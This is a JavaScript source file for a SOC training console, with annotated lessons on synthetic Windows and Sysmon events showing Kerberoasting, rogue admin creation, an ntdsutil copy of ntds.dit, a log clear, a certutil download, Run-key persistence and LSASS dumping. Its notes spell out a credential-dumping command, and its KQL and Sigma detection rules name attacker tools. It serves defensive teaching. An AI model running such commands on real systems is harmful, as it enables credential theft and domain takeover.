        { m: "<EventID>4768<", flag: "info", note: "4768: an account asked the domain controller for a ticket-granting ticket (TGT), the Kerberos version of signing in." },
        { m: "<Computer>DC01", flag: "info", note: "Kerberos events live on the domain controller that issued the ticket. To see Kerberos activity you need the DCs' Security logs." },
        { m: "TargetUserName\">bob\\.okafor<", flag: "info", note: "In 4768 the target is the account asking for its own TGT." },
        { m: "ServiceName\">krbtgt", flag: "info", note: "A TGT is a ticket for the krbtgt service: the key that lets the account ask for every other ticket." },
        { m: "TicketEncryptionType\">0x12", flag: "good", note: "0x12 is AES256, the normal modern choice." },
        { m: "PreAuthType\">2", flag: "info", note: "Type 2: the client proved it knows the password before getting the ticket. PreAuthType 0 would mean pre-authentication is off for this account, which AS-REP roasting abuses." },
        { m: "\"Status\">0x0", flag: "good", note: "0x0: the ticket was issued. A refused request carries a Kerberos error code here instead; wrong passwords during pre-authentication are logged separately, as 4771." },
        { m: "IpAddress\">::ffff:10\\.20\\.1\\.12", flag: "info", note: "An IPv4 address written in IPv6 form. Strip ::ffff: before you compare it with other logs. 10.20.1.12 is WS-BOB01." },
        { m: "<EventID>4769<", flag: "info", note: "4769: a service ticket was requested. Every share, website or database a domain user opens produces one, so this event is very common." },
        { m: "TargetUserName\">bob\\.okafor@", flag: "info", note: "Confusingly, in 4769 TargetUserName is the account that asked, with the realm added." },
        { m: "ServiceName\">svc-sql", flag: "red", note: "The service is a user account (no $ at the end), not a computer. Its ticket is encrypted with a key made from svc-sql's password, so whoever holds the ticket can guess that password offline." },
        { m: "TicketOptions\">0x40810000", flag: "info", note: "Ticket flags requested by the client. They differ from the TGT's above; on their own they prove little." },
        { m: "TicketEncryptionType\">0x17", flag: "red", note: "0x17 is RC4, the old encryption type that is fast to crack. Asking for RC4 when the domain supports AES is the main tell of Kerberoasting tools." },
        { m: "\"Status\">0x0", flag: "info", note: "The domain controller granted the ticket. Kerberoasting needs no special rights and nothing fails: only the pattern gives it away." },
      ],
      lookFor: ["Several 4769s from one account to user-run services within seconds", "TicketEncryptionType 0x17 (RC4)", "ServiceName without a trailing $", "The same source IP in later logon events"],
      quiz: [{ q: "Which combination makes these 4769 events look like Kerberoasting?", options: ["RC4 tickets for several user-account services from one account within seconds", "Status 0x0 on every ticket", "The IP address in IPv6 form"], a: 0, why: "Each 4769 alone is ordinary. Four RC4 tickets for user-run services in under three seconds, from one workstation, is the shape." }],
      detect: { label: "A detection idea (KQL over SecurityEvent)", code: "SecurityEvent\n| where EventID == 4769 and TicketEncryptionType == \"0x17\"\n| where ServiceName !endswith \"$\" and ServiceName != \"krbtgt\"\n| summarize Services = dcount(ServiceName) by TargetUserName, IpAddress, bin(TimeGenerated, 5m)\n| where Services >= 3" },
      terms: ["kerberoasting", "tgt", "service-ticket", "kerberos-encryption-type", "service-account"] },

    { id: "win-newadmin", lang: "XML", group: "Windows event logs", level: "core", title: "A new account, made an administrator (4720, 4732)",
      source: { kind: "winlog", ref: "Synthetic Security events from DC01, 18 November 01:22 UTC (Windows logs page). Written for this console." },
      intro: "Thirty seconds after svc-backup logged on from WS-BOB01, it created an account and put it in the domain controllers' Administrators group. Two short events, a whole persistence step.",
      code: winXml((e) => e.id === 4720, (e) => e.id === 4732),
      notes: [
        { m: "<EventID>4720<", flag: "info", note: "4720: a user account was created. For domain accounts it is logged on the domain controller that made the change." },
        { m: "TimeCreated", flag: "red", note: "01:22 UTC, 30 seconds after svc-backup's logon. New starters are not created in the middle of the night by hand." },
        { m: "TargetUserName\">adm-tmp", flag: "red", note: "The new account. A name that looks like an admin naming scheme, marked temporary: easy to overlook, and temporary accounts are rarely removed." },
        { m: "SubjectUserName\">svc-backup", flag: "red", note: "Who created it: a backup service account. Accounts are made by the identity team or an HR-driven process, never by a backup job." },
        { m: "SubjectLogonId\">0x8a3f21", flag: "info", note: "svc-backup's network session from WS-BOB01, the same value as in its 4624 and 4672." },
        { m: "NewUacValue", flag: "info", note: "Account flags in Windows' internal form. They are spelled out on the UserAccountControl lines below." },
        { m: "%%2080", flag: "info", note: "%%2080 Account Disabled, %%2082 Password Not Required, %%2084 Normal Account. Every new account starts disabled; a 4722 (account enabled) follows when someone switches it on." },
        { m: "<EventID>4732<", flag: "info", note: "4732: a member was added to a security-enabled local group. On a domain controller, the Builtin groups are the DCs' own groups." },
        { m: "MemberName\">CN=adm-tmp", flag: "red", note: "The member added, as a directory path (distinguished name): adm-tmp in the Users container of corp.example." },
        { m: "TargetUserName\">Administrators", flag: "red", note: "The group: Builtin\\Administrators. Administrators on a domain controller control every DC, which in practice means the whole domain." },
        { m: "TargetSid\">S-1-5-32-544", flag: "good", note: "The well-known SID of Builtin\\Administrators, the same on every Windows machine. Match on this, not the name: group names are translated on non-English systems and can be renamed." },
        { m: "SubjectUserName\">svc-backup", flag: "red", note: "Same actor, same session. Account created, made admin, and five minutes later used to RDP into the DC." },
      ],
      lookFor: ["4720 by a service account, or at an odd hour", "4732 or 4728 into Administrators, Domain Admins or similar groups", "Match groups by SID (S-1-5-32-544), not by name", "The SubjectLogonId, to find where the actor came from"],
      quiz: [{ q: "Why match the group on S-1-5-32-544 rather than on the name Administrators?", options: ["Group names can be translated or renamed; the well-known SID never changes", "SIDs are shorter", "4732 has no group name"], a: 0, why: "On a French system the group is Administrateurs. The SID S-1-5-32-544 is the same everywhere." }],
      detect: { label: "A detection idea (KQL over SecurityEvent)", code: "SecurityEvent\n| where EventID in (4732, 4728, 4756)\n| where TargetSid in (\"S-1-5-32-544\") or TargetUserName in~ (\"Domain Admins\", \"Enterprise Admins\")\n| project TimeGenerated, Computer, SubjectUserName, MemberName, TargetUserName" },
      terms: ["privileged-account", "well-known-sid", "persistence", "logon-id"] },

    { id: "win-cleared", lang: "XML", group: "Windows event logs", level: "core", title: "A command line, then a cleared log (4688, 1102)",
      source: { kind: "winlog", ref: "Synthetic Security events from DC01, 18 November 01:30 and 01:36 UTC (Windows logs page). Written for this console." },
      intro: "The process start behind alert S06 as Windows itself records it, and what the attacker did six minutes later.",
      code: winXml((e) => e.id === 4688 && /ntdsutil/.test(e.data.NewProcessName), (e) => e.id === 1102),
      notes: [
        { m: "<EventID>4688<", flag: "info", note: "4688: a new process was created. Built into Windows, so it exists even without Sysmon, but the command line is only recorded when that audit setting is switched on." },
        { m: "SubjectUserName\">adm-tmp", flag: "red", note: "The account created 8 minutes earlier, now running commands on the domain controller." },
        { m: "SubjectLogonId\">0x8b1c04", flag: "info", note: "The RDP session from the 4624 lesson." },
        { m: "NewProcessName", flag: "red", note: "ntdsutil.exe manages the Active Directory database. Admins rarely run it; attackers use it to copy that database." },
        { m: "TokenElevationType\">%%1937", flag: "info", note: "%%1937: an elevated token (run as administrator). %%1938 is a limited token, %%1936 a full token without a UAC prompt." },
        { m: "CommandLine", flag: "red", note: "&quot; is how XML writes a double quote; any XML parser turns it back. Decoded: ntdsutil \"ac i ntds\" \"ifm\" \"create full C:\\Windows\\Temp\\ntds\": activate the NTDS instance, then install-from-media writes a full copy of ntds.dit (every account's password hash) and the SYSTEM hive (the key to decrypt it) into a temp folder." },
        { m: "ParentProcessName", flag: "info", note: "The parent was cmd.exe. 4688 gives the parent's path but not its command line; Sysmon 1 gives both." },
        { m: "MandatoryLabel\">S-1-16-12288", flag: "info", note: "Integrity level High: an elevated process." },
        { m: "Microsoft-Windows-Eventlog", flag: "info", note: "A different provider: the event log service itself writes 1102." },
        { m: "<EventID>1102<", flag: "red", note: "1102: the Security log was cleared. On a server this is almost never legitimate." },
        { m: "SystemTime=\"2026-11-18T01:36", flag: "red", note: "01:36, one minute after alert S06 fired on the ntdsutil command. Too late for the attacker: the events had already been forwarded to the SIEM. That is why logs leave the machine." },
        { m: "<UserData>", flag: "info", note: "1102 keeps its fields in UserData, not EventData. A parser that only reads EventData sees an empty event; check both." },
        { m: "<SubjectUserName>adm-tmp", flag: "red", note: "Who cleared it, and the logon ID ties it to the same RDP session." },
      ],
      lookFor: ["ntdsutil, vssadmin or copies of ntds.dit on a domain controller", "1102 (Security) or 104 (System) log clearing", "UserData as well as EventData when you parse", "Forwarded copies in the SIEM survive a local clear"],
      quiz: [{ q: "The Security log on DC01 was cleared at 01:36. Why can you still read adm-tmp's logon and commands?", options: ["They were forwarded to the SIEM as they happened", "Event 1102 restores the previous log", "Windows keeps a hidden copy of cleared logs"], a: 0, why: "Clearing removes the local copy only. Central collection is what makes the attacker's cleanup visible instead of effective." }],
      hunt: { label: "The same ntdsutil command in the EDR table", q: "DeviceProcessEvents\n| where DeviceName == \"DC01\" and FileName =~ \"ntdsutil.exe\"\n| project Timestamp, AccountName, InitiatingProcessFileName, ProcessCommandLine" },
      detect: { label: "A detection idea (KQL over SecurityEvent)", code: "SecurityEvent\n| where EventID == 1102\n| project TimeGenerated, Computer, Activity" },
      terms: ["log-clearing", "ntds-dit", "command-line", "domain-controller"] },

    { id: "sysmon-1", lang: "XML", group: "Windows event logs", level: "start here", title: "Sysmon 1: a process start, in full detail",
      source: { kind: "winlog", ref: "Synthetic Sysmon event from WS-DAN01, 19 November 09:45 UTC; it matches DeviceProcessEvents PR-00595. Written for this console." },
      intro: "The certutil download from the Living off the land lesson, as Sysmon records it. Compare it with 4688: Sysmon adds hashes, the parent's command line and a GUID that ties this process to its network and file events.",
      code: winXml((e) => e.id === 1 && /certutil/.test(e.data.Image)),
      notes: [
        { m: "Microsoft-Windows-Sysmon\"", flag: "info", note: "Sysmon is a free Microsoft tool that has to be installed and given a configuration. It writes to its own log, not the Security log." },
        { m: "<EventID>1<", flag: "info", note: "Sysmon event 1: process creation." },
        { m: "<Channel>Microsoft-Windows-Sysmon", flag: "info", note: "The log name to collect: Microsoft-Windows-Sysmon/Operational." },
        { m: "RuleName", flag: "info", note: "A label from the Sysmon configuration rule that matched. Helpful context written by whoever wrote the config, not proof of anything." },
        { m: "UtcTime", flag: "info", note: "Sysmon's own timestamp, in UTC with a space instead of the T." },
        { m: "ProcessGuid", flag: "good", note: "A unique ID for this process. Process IDs are reused within minutes; GUIDs are not. Sysmon events 3, 10, 11 and 13 from this process carry the same GUID." },
        { m: "\"Image\"", flag: "red", note: "The program that ran: certutil.exe, the certificate tool used to download a file." },
        { m: "OriginalFileName", flag: "good", note: "The name compiled into the file. If someone renames certutil.exe to notes.exe, Image changes but this does not." },
        { m: "\"CommandLine\"", flag: "red", note: "-urlcache -split -f with an http URL: a download to the user's Temp folder. 203.0.113.88 is on the lab's threat-intel list as MalwareDownload." },
        { m: "\"User\"", flag: "info", note: "The account the process ran as, domain\\user." },
        { m: "\"LogonId\"", flag: "info", note: "The logon session. The same value is the TargetLogonId of the user's 4624 in the Security log: the bridge between the two logs." },
        { m: "IntegrityLevel\">Medium", flag: "info", note: "Not elevated. A normal user can download a file; no admin rights were needed for this step." },
        { m: "\"Hashes\"", flag: "good", note: "File hashes (here SHA256 and the import hash). Look them up in threat intel; 4688 has no hashes at all." },
        { m: "ParentProcessGuid", flag: "info", note: "The parent's GUID. Follow it to the parent's own event 1 to walk up the process tree." },
        { m: "\"ParentImage\"", flag: "red", note: "The parent was cmd.exe, and cmd.exe's own parent was EXCEL.EXE: a spreadsheet started a shell that downloaded a file." },
        { m: "ParentCommandLine", flag: "info", note: "The parent's full command line. %TEMP% was expanded by the time certutil ran, which is why the two command lines differ." },
      ],
      lookFor: ["Image and OriginalFileName together (renamed tools)", "CommandLine and ParentImage: what ran and what started it", "Hashes to look up", "ProcessGuid and LogonId to join to other events"],
      quiz: [{ q: "Which field lets you find this process's network connection and the file it wrote?", options: ["ProcessGuid", "ProcessId", "UtcTime"], a: 0, why: "ProcessGuid is unique per process and repeated in events 3 and 11. ProcessId is reused, and timestamps only get you close." }],
      hunt: { label: "The download in the network table", q: "DeviceNetworkEvents\n| where InitiatingProcessFileName =~ \"certutil.exe\"\n| project Timestamp, DeviceName, RemoteIP, RemoteUrl" },
      detect: { label: "A detection idea (Sigma style)", code: "logsource:\n  product: windows\n  category: process_creation   # Sysmon 1 or 4688\ndetection:\n  selection:\n    OriginalFileName: 'CertUtil.exe'\n    CommandLine|contains|all: ['-urlcache', 'http']\n  condition: selection" },
      terms: ["sysmon", "process-guid", "lolbin", "hash"] },

    { id: "sysmon-implant", lang: "JSON", group: "Windows event logs", level: "core", title: "Sysmon 11, 13 and 3: an implant lands, persists and calls home",
      source: { kind: "winlog", ref: "Synthetic Sysmon events from WS-BOB01, 17 November 00:57 to 01:00 UTC; the connection matches DeviceNetworkEvents NE-00954. Written for this console." },
      intro: "Three Sysmon events from WS-BOB01 in the JSON form a log shipper sends to the SIEM: the DLL lands on disk, writes itself an autostart, and makes its first connection.",
      code: winJson((e) => e.id === 11 && /msupd/.test(e.data.TargetFilename), (e) => e.id === 13 && e.host === "WS-BOB01", (e) => e.id === 3 && e.host === "WS-BOB01"),
      notes: [
        { m: "\"EventID\": 11", flag: "info", note: "Sysmon 11: a file was created. JSON keeps the same fields as the XML; every EventData value is still text." },
        { m: "explorer\\.exe\"", flag: "info", note: "Explorer wrote the file: the user saved or unzipped it. In JSON every backslash is doubled; json.loads turns \\\\ back into one." },
        { m: "TargetFilename", flag: "red", note: "A DLL in the user's Roaming profile, with a name that imitates a Microsoft update. Real system DLLs live under C:\\Windows." },
        { m: "\"EventID\": 13", flag: "info", note: "Sysmon 13: a registry value was set." },
        { m: "\"EventType\": \"SetValue\"", flag: "info", note: "SetValue: a value was written. Sysmon 12 covers keys being created or deleted." },
        { m: "rundll32\\.exe\",", flag: "red", note: "rundll32 wrote the value, 31 seconds after it loaded msupd.dll: the DLL installing its own autostart." },
        { m: "\"TargetObject\"", flag: "red", note: "HKU\\<SID> is this user's registry hive; ...\\CurrentVersion\\Run starts the value's command at every logon. The value name imitates Edge's updater." },
        { m: "\"Details\"", flag: "red", note: "The command that will run at every logon: the same rundll32 line. Eradication means removing this value as well as the DLL." },
        { m: "\"ProcessGuid\"", flag: "info", note: "Explorer's GUID: the process that wrote the file." },
        { m: "\"ProcessGuid\"", flag: "good", note: "The rundll32 process's GUID. The network event below carries the same GUID: one process set the Run key and called home." },
        { m: "\"EventID\": 3", flag: "info", note: "Sysmon 3: a network connection. Configurations usually log only chosen processes or ports, because this event is very frequent." },
        { m: "\"Initiated\": \"true\"", flag: "info", note: "true means this machine opened the connection: outbound." },
        { m: "\"DestinationIp\": \"203\\.0\\.113\\.88\"", flag: "red", note: "The lab's MalwareDownload server. The network table shows 40 connections from WS-BOB01 to it, about one a minute: beaconing (alert C01)." },
        { m: "\"DestinationPort\": \"443\"", flag: "info", note: "The HTTPS port, so the traffic blends in with web browsing. The port is text here too; compare it as \"443\" or convert it." },
      ],
      lookFor: ["Files landing in AppData, Temp or Downloads", "Run and RunOnce keys written by anything but an installer", "One ProcessGuid across file, registry and network events", "Outbound connections from rundll32, regsvr32 or mshta"],
      quiz: [{ q: "After you isolate WS-BOB01 and delete msupd.dll, what else must go before it reconnects?", options: ["The EdgeUpdateCore Run value", "The DestinationPort", "explorer.exe"], a: 0, why: "The Run value would try to load the DLL again at the next logon. Persistence is removed during eradication." }],
      hunt: { label: "The whole beacon in the network table", q: "DeviceNetworkEvents\n| where DeviceName == \"WS-BOB01\" and RemoteIP == \"203.0.113.88\"\n| summarize Connections = count(), First = min(Timestamp), Last = max(Timestamp) by InitiatingProcessFileName" },
      detect: { label: "A detection idea (Sigma style)", code: "logsource:\n  product: windows\n  category: registry_set   # Sysmon 13\ndetection:\n  selection:\n    TargetObject|contains: '\\CurrentVersion\\Run\\'\n    Image|endswith: ['\\rundll32.exe', '\\regsvr32.exe', '\\mshta.exe']\n  condition: selection" },
      terms: ["run-key", "persistence", "process-guid", "c2", "json-lines"] },

    { id: "sysmon-lsass", lang: "JSON", group: "Windows event logs", level: "core", title: "Sysmon 10: who opened LSASS, and how",
      source: { kind: "winlog", ref: "Synthetic Sysmon events from WS-GRACE01, 16 November (Windows logs page). Written for this console." },
      intro: "Two processes opened LSASS on the same machine on the same day: one to steal from it, one to scan it. The access mask tells them apart.",
      code: winJson((e) => e.id === 10 && e.host === "WS-GRACE01" && /rundll32/.test(e.data.SourceImage), (e) => e.id === 10 && e.host === "WS-GRACE01" && /MsMpEng/.test(e.data.SourceImage)),
      notes: [
        { m: "\"EventID\": 10", flag: "info", note: "Sysmon 10: one process opened another. Configurations usually watch only lsass.exe, because this event would otherwise be very noisy." },
        { m: "\"RuleName\"", flag: "info", note: "The config tagged it with the ATT&CK technique for LSASS memory dumping." },
        { m: "rundll32\\.exe\",", flag: "red", note: "The source: rundll32. Its own Sysmon 1 shows the command (comsvcs.dll MiniDump) and its parent, updater.exe from the user's Temp folder, which beacons to 203.0.113.77." },
        { m: "lsass\\.exe\",", flag: "red", note: "The target: LSASS, the process that holds logon secrets in memory." },
        { m: "\"GrantedAccess\": \"0x1FFFFF\"", flag: "red", note: "0x1FFFFF is every right there is, including reading memory (bit 0x0010). Dumping tools ask for this or for 0x1010/0x1410." },
        { m: "comsvcs\\.dll", flag: "red", note: "The call stack that made the request. comsvcs.dll in it means its MiniDump export did the work: the same technique as the homelab Sigma rule." },
        { m: "SourceUser.*grace", flag: "red", note: "grace.lee is in IT and has admin rights, which is exactly what makes her machine worth dumping." },
        { m: "MsMpEng\\.exe\",", flag: "good", note: "Microsoft Defender's engine. Antivirus opens LSASS routinely to scan it." },
        { m: "\"GrantedAccess\": \"0x1000\"", flag: "good", note: "0x1000: query limited information, with no read-memory bit. Test the bit, not the text: \"0x1000\" contains \"10\", so a string search for 10 would flag Defender." },
      ],
      lookFor: ["TargetImage lsass.exe with GrantedAccess that includes 0x0010", "Unexpected SourceImage: rundll32, powershell, tools in user folders", "CallTrace naming comsvcs.dll, dbghelp.dll or unknown modules", "A dump file (Sysmon 11) seconds later"],
      quiz: [{ q: "Which GrantedAccess values include the read-memory bit 0x0010?", options: ["0x1FFFFF and 0x1410, but not 0x1000", "Only 0x1FFFFF", "All three, because each contains \"10\""], a: 0, why: "0x1FFFFF & 0x10 and 0x1410 & 0x10 are non-zero; 0x1000 & 0x10 is zero. Treat masks as numbers." }],
      hunt: { label: "The implant that started the dump, in the network table", q: "DeviceNetworkEvents\n| where DeviceName == \"WS-GRACE01\" and RemoteIP == \"203.0.113.77\"\n| summarize Connections = count(), First = min(Timestamp) by InitiatingProcessFileName" },
      detect: { label: "A detection idea (Sigma style)", code: "logsource:\n  product: windows\n  category: process_access   # Sysmon 10\ndetection:\n  selection:\n    TargetImage|endswith: '\\lsass.exe'\n    CallTrace|contains: 'comsvcs.dll'\n  condition: selection" },
      terms: ["lsass", "granted-access", "credential-dumping", "sysmon"] },
  ];

  window.SLC_SCRIPT_LESSONS = LESSONS;

  window.SLC_EXTS = (window.SLC_EXTS || []).concat(function (api) {
    const { h, term, info, chip, state, render } = api;
    const soc = api.ext || {};
    const SS = { sel: {}, inline: false, quiz: {} };

    function codeOf(L) {
      if (L.code) return { text: L.code, from: null };
      const f = (state.snap.homelab.files || {})[L.source.file];
      if (!f) return null;
      let lines = f.text.split("\n");
      if (L.source.section) {
        const [a, b] = L.source.section.map((x) => new RegExp(x));
        const i = lines.findIndex((l) => a.test(l)); const j = lines.findIndex((l, k) => k > i && b.test(l));
        if (i >= 0) lines = lines.slice(i, j > i ? j : undefined);
      }
      while (lines.length && !lines[lines.length - 1].trim()) lines.pop();
      return { text: lines.join("\n"), from: f.path };
    }
    function attach(L, lines) {
      const used = new Set(); const at = {};
      L.notes.forEach((n, ni) => { const re = new RegExp(n.m); const i = lines.findIndex((l, k) => !at[k] && re.test(l)); if (i >= 0) { at[i] = n; used.add(ni); } });
      return { at, missing: L.notes.filter((_, ni) => !used.has(ni)) };
    }

    function renderScripts() {
      const id = state.scriptId; const L = LESSONS.find((x) => x.id === id);
      const ev = JSON.parse(localStorage.getItem("slc-events") || "{}");
      if (!L) {
        const langs = [...new Set(LESSONS.map((x) => x.group || x.lang))];
        return h("div", { class: "page" },
          h("div", { class: "pagehead" }, h("div", null, h("h1", null, "Read scripts"),
            h("p", null, "Line-by-line lessons on the code an analyst meets: attacker one-liners from the lab's logs, persistence tricks, an analyst's own script, network commands, and the Sigma, KQL and setup scripts from detection-homelab. Windows Security and Sysmon events, read the same way. Click any marked line to read its note."))),
          langs.map((lg) => h("section", { class: "section" }, h("header", null, h("h2", null, lg),
              lg === "Windows event logs" ? h("p", null, "Raw Security and Sysmon events, read field by field. The cheat sheet and every event are on the ", h("a", { href: "#/winlogs" }, "Windows logs"), " page.") : null),
            h("div", { class: "practice" }, LESSONS.filter((x) => (x.group || x.lang) === lg).map((x) => h("a", { class: "panel pcard", href: "#/scripts/" + x.id },
              h("div", { class: "pc-top" }, chip(x.level === "start here" ? "accent" : "neutral", x.level), ev["script:" + x.id] ? chip("ok", "read") : null),
              h("b", null, x.title), h("p", null, x.intro)))))));
      }
      const code = codeOf(L);
      if (!code) return h("div", { class: "page" }, h("h1", null, L.title), h("p", { class: "empty" }, "This lesson reads a file from detection-homelab that is not in this snapshot."));
      const lines = code.text.split("\n"); const { at } = attach(L, lines);
      const marked = Object.keys(at).map(Number).sort((a, b) => a - b);
      const sel = SS.sel[L.id] ?? marked[0];
      const note = at[sel];
      const flagChip = (f) => f === "red" ? chip("bad", "red flag") : f === "good" ? chip("ok", "good practice") : chip("neutral", "note");
      const go = (k) => { SS.sel[L.id] = k; render(); setTimeout(() => document.querySelector(`.cl[data-i="${k}"]`)?.focus(), 0); };
      const codeView = h("ol", { class: "codeview lang-" + L.lang.toLowerCase(), "aria-label": `${L.lang} code, ${lines.length} lines` },
        lines.map((ln, i) => {
          const n = at[i]; const isSel = i === sel;
          return h("li", { class: "cl" + (n ? " has-note flag-" + n.flag : "") + (isSel ? " sel" : ""), "data-i": String(i),
            tabindex: n ? "0" : null, role: n ? "button" : null, "aria-pressed": n ? String(isSel) : null, "aria-label": n ? `Line ${i + 1}: ${ln.trim()}. ${n.flag === "red" ? "Red flag." : ""} Show note.` : null,
            onclick: n ? () => go(i) : null,
            onkeydown: n ? (e) => { const k = marked.indexOf(i);
              if (e.key === "ArrowDown" || e.key === "j") { e.preventDefault(); if (k < marked.length - 1) go(marked[k + 1]); }
              if (e.key === "ArrowUp" || e.key === "k") { e.preventDefault(); if (k > 0) go(marked[k - 1]); }
              if (e.key === "Enter" || e.key === " ") { e.preventDefault(); go(i); } } : null },
            h("span", { class: "ln", "aria-hidden": "true" }, String(i + 1)),
            h("code", null, ln || " "),
            n && SS.inline ? h("div", { class: "inline-note" }, flagChip(n.flag), " ", n.note) : null);
        }));
      const pos = marked.indexOf(sel);
      const src = L.source.kind === "homelab" ? `From the detection-homelab project: ${code.from}` : L.source.kind === "lab" ? `From the lab's synthetic logs: ${L.source.ref}` : L.source.ref;
      return h("div", { class: "page" },
        h("p", { class: "crumbs" }, h("a", { href: "#/scripts" }, "Read scripts"), " / ", L.lang),
        h("div", { class: "pagehead" }, h("div", null, h("h1", null, L.title), h("p", null, L.intro), h("p", { class: "faint" }, src),
          h("p", { class: "faint" }, "Ideas: ", L.terms.map((t) => [term(t), " "])))),
        h("div", { class: "script-grid" },
          h("section", { class: "panel codepanel" },
            h("div", { class: "blockhead" }, h("h3", null, L.lang), h("p", null, `${marked.length} annotated lines. Click one, or use the arrow keys.`),
              h("label", { class: "inline-toggle" }, h("input", { type: "checkbox", checked: SS.inline || null, onchange: (e) => { SS.inline = e.target.checked; render(); } }), " Show every note inline")),
            codeView),
          h("aside", { class: "panel notepanel", "aria-live": "polite" },
            note ? [h("div", { class: "blockhead" }, h("h3", null, `Line ${sel + 1}`), flagChip(note.flag)),
              h("pre", { class: "note-line" }, lines[sel].trim()),
              h("p", { class: "note-text" }, note.note),
              h("div", { class: "note-nav" },
                h("button", { type: "button", class: "btn small", disabled: pos <= 0 || null, onclick: () => go(marked[pos - 1]) }, "Previous note"),
                h("span", { class: "faint" }, `${pos + 1} of ${marked.length}`),
                h("button", { type: "button", class: "btn small primary", disabled: pos >= marked.length - 1 || null, onclick: () => go(marked[pos + 1]) }, "Next note"))]
              : h("p", { class: "empty" }, "Select a marked line."))),
        h("div", { class: "cards" },
          h("section", { class: "panel card" }, h("h3", null, "What to look for"), h("ul", { class: "lookfor" }, L.lookFor.map((x) => h("li", null, x)))),
          h("section", { class: "panel card" }, h("h3", null, "Check yourself"), L.quiz.map((q, qi) => { const r = SS.quiz[L.id + qi];
            return h("div", { class: "quiz" }, h("p", { class: "b" }, q.q), h("div", { class: "quiz-opts" }, q.options.map((o, i) => h("button", { type: "button", class: "callbtn" + (r === i ? (i === q.a ? " c-benign" : " c-tp") : ""), "aria-pressed": String(r === i), onclick: () => { SS.quiz[L.id + qi] = i; if (i === q.a) api.logEvent("script-quiz:" + L.id); render(); } }, o))),
              r !== undefined ? h("p", { class: r === q.a ? "okbox" : "warnbox" }, h("b", null, r === q.a ? "Right. " : "Not quite. "), r === q.a ? q.why : "Look again at the marked lines.") : null); })),
          L.hunt || L.detect ? h("section", { class: "panel card wide" },
            L.hunt ? [h("h3", null, "Hunt it"), h("p", null, L.hunt.label), h("pre", { class: "kqlbox" }, L.hunt.q), h("button", { type: "button", class: "btn small primary", onclick: () => soc.openHunt && soc.openHunt(L.hunt.q) }, "Open in Hunt")] : null,
            L.detect ? [h("h3", { class: L.hunt ? "mt" : "" }, L.detect.label), h("pre", { class: "kqlbox" }, L.detect.code)] : null) : null),
        h("div", { class: "lesson-done" }, ev["script:" + L.id] ? chip("ok", "marked as read") :
          h("button", { type: "button", class: "btn primary", onclick: () => { api.logEvent("script:" + L.id); render(); } }, "Mark as read"),
          " ", (() => { const i = LESSONS.indexOf(L); const nx = LESSONS[i + 1]; return nx ? h("a", { href: "#/scripts/" + nx.id }, "Next lesson: " + nx.title) : h("a", { href: "#/scripts" }, "All lessons"); })()));
    }
    return { scripts: renderScripts, scriptAttach: (L, text) => attach(L, text.split("\n")) };
  });
})();
